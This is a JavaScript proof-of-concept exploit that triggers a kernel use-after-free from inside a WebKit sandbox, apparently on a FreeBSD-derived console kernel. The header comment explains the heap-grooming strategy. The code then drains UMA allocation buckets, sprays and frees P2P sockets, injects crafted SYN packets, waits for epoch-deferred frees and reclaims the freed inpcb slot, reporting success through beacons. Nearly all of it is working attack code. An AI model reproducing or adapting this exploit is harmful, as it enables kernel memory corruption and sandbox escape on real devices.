// S1 UAF repro — PIN-FREE depot reclaim. cpuset_setaffinity is gated in WebKit (rax=-1), so same-CPU
// reclaim via pinning is impossible, and nanosleep migrates. But the inpcb free is epoch-deferred (runs
// uma_zfree in an epoch callback on an arbitrary CPU) AND UMA's depot is GLOBAL. So:
//   drain OUR allocbucket (ND) -> alloc NF fillers -> inject SYN (sc+0x98=L1) -> close L1 + ALL fillers
//   (NF+1 deferred frees fill the callback-CPU magazine until full buckets, incl L1's, FLUSH to the depot)
//   -> epoch wait (deferred frees complete; migration harmless, depot is global) -> reclaim NR (our empty
//   allocbucket imports buckets from the depot -> pops L1's slot as a live udpp2p inpcb) -> relisten + SYN.
//   recv2>0 => freed L1 slot reused by a live inpcb => UAF fired. udpp2p inpcb zone = 0x1d8 (kernel-verified).
// Beacons: S1D.

const P = 0x5000, S = 0x1234, Q = 0x6001, P2PUDP = 3658;
const ND = 8;                 // drain our allocbucket (so reclaim imports from the depot)
const NF = 24;                // fillers freed WITH L1 -> flush full buckets (incl L1) to the global depot
const NR = 30;                // reclaim allocs: import buckets from the depot, pop L1's slot
const EPOCH_NS = 150000000;   // 150 ms: let the epoch-deferred uma_zfree batch complete
const SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_LISTEN = 0x6a, SYS_CLOSE = 0x6;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_GETPID = 0x14;
const DGRAM = 2, MSG_DONTWAIT = 0x80, P2P = 10;

function sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }
function sin(port) {
  const s = malloc(16);
  write8(s, 16); write8(s + 1, AF_INET); write8(s + 2, (port >> 8) & 0xff); write8(s + 3, port & 0xff);
  write8(s + 4, 0x7f); write8(s + 7, 1); return s;
}
function injbuf() {
  const b = [0xff, 0x87, (S >> 8) & 0xff, S & 0xff, (P >> 8) & 0xff, P & 0xff,
    0x11, 0x11, 0x11, 0x11, 0, 0, 0, 0, 0x50, 0x02, 0xff, 0xff, 0, 0, 0, 0];
  const p = malloc(b.length); for (let i = 0; i < b.length; i++) write8(p + i, b[i]); return { p, len: b.length };
}

let st = null;

function poc_run() {
  const bk = native_context.stage.backing;
  const sinP = sin(P), sinQ = sin(Q), sinU = sin(P2PUDP), inj = injbuf();
  const calls = []; let slot = 1; const push = (c) => { calls.push(c); return slot++; };
  const ts = (ns) => { const t = malloc(16); write64(t, 0); write64(t + 8, ns); return t; };

  const u = sc(SYS_SOCKET, [AF_INET, DGRAM, 0]); u.socket = true; push(u);
  const ubind = sc(SYS_BIND, [0, sinQ, 16]);
  const l1 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l1);
  const l1bind = sc(SYS_BIND, [0, sinP, 16]); const l1lis = sc(SYS_LISTEN, [0, 1]);
  const l1close = sc(SYS_CLOSE, [0]);
  l1.forward = [{ to: l1bind, arg: 0 }, { to: l1lis, arg: 0 }, { to: l1close, arg: 0 }];
  const rb1 = malloc(64), rb2 = malloc(64);
  const inj1 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const inj2 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const rcv1 = sc(SYS_RECVFROM, [0, rb1, 64, MSG_DONTWAIT, 0, 0]);
  const rcv2 = sc(SYS_RECVFROM, [0, rb2, 64, MSG_DONTWAIT, 0, 0]);
  u.forward = [{ to: ubind, arg: 0 }, { to: inj1, arg: 0 }, { to: rcv1, arg: 0 }, { to: inj2, arg: 0 }, { to: rcv2, arg: 0 }];

  push(ubind); push(l1bind); push(l1lis);
  const sl_i1 = push(inj1); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r1 = push(rcv1);

  for (let i = 0; i < ND; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));   // drain our allocbucket (kept open)
  const fillers = [];
  for (let i = 0; i < NF; i++) { const f = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(f); fillers.push(f); }
  const sl_cl = push(l1close);
  for (const f of fillers) { const c = sc(SYS_CLOSE, [0]); f.forward = [{ to: c, arg: 0 }]; push(c); }

  push(sc(SYS_NANOSLEEP, [ts(EPOCH_NS), 0]));                              // epoch grace (migration harmless; depot is global)

  for (let i = 0; i < NR; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));   // reclaim: import depot buckets, pop L1

  const l2 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l2);
  const l2bind = sc(SYS_BIND, [0, sinP, 16]); const l2lis = sc(SYS_LISTEN, [0, 1]);
  l2.forward = [{ to: l2bind, arg: 0 }, { to: l2lis, arg: 0 }];
  const sl_l2b = push(l2bind); push(l2lis);
  const sl_i2 = push(inj2); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r2 = push(rcv2);
  const sl_live = push(sc(SYS_GETPID, []));

  st = { sl_i1, sl_r1, sl_cl, sl_l2b, sl_i2, sl_r2, sl_live, rb1: rb1 - bk, rb2: rb2 - bk };
  return calls;
}

function R(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function H(off, n) { let s = ''; for (let i = 0; i < n; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0'); return s; }

function poc_main() {
  if (!st) { beacon('S1D', 'state missing'); flush_beacons(); return; }
  const r1 = R(st.sl_r1), r2 = R(st.sl_r2);
  beacon('S1D', `ND=${ND} NF=${NF} NR=${NR} inject1=${R(st.sl_i1)} recv1=${r1} ${r1 > 0 ? H(st.rb1, Math.min(r1, 16)) : ''} close=${R(st.sl_cl)} l2bind=${R(st.sl_l2b)}`);
  flush_beacons();
  beacon('S1D', `inject2=${R(st.sl_i2)} recv2=${r2} ${r2 > 0 ? H(st.rb2, Math.min(r2, 16)) : ''} LIVE=${R(st.sl_live)}`);
  flush_beacons();
  beacon('S1D', `VERDICT path=${r1 > 0 ? 'OK' : 'NO-BASELINE'} UAF=${r2 > 0 ? 'FIRED(depot reclaim landed freed inpcb)' : 'silent'} [pin-free depot]`);
  flush_beacons();
}
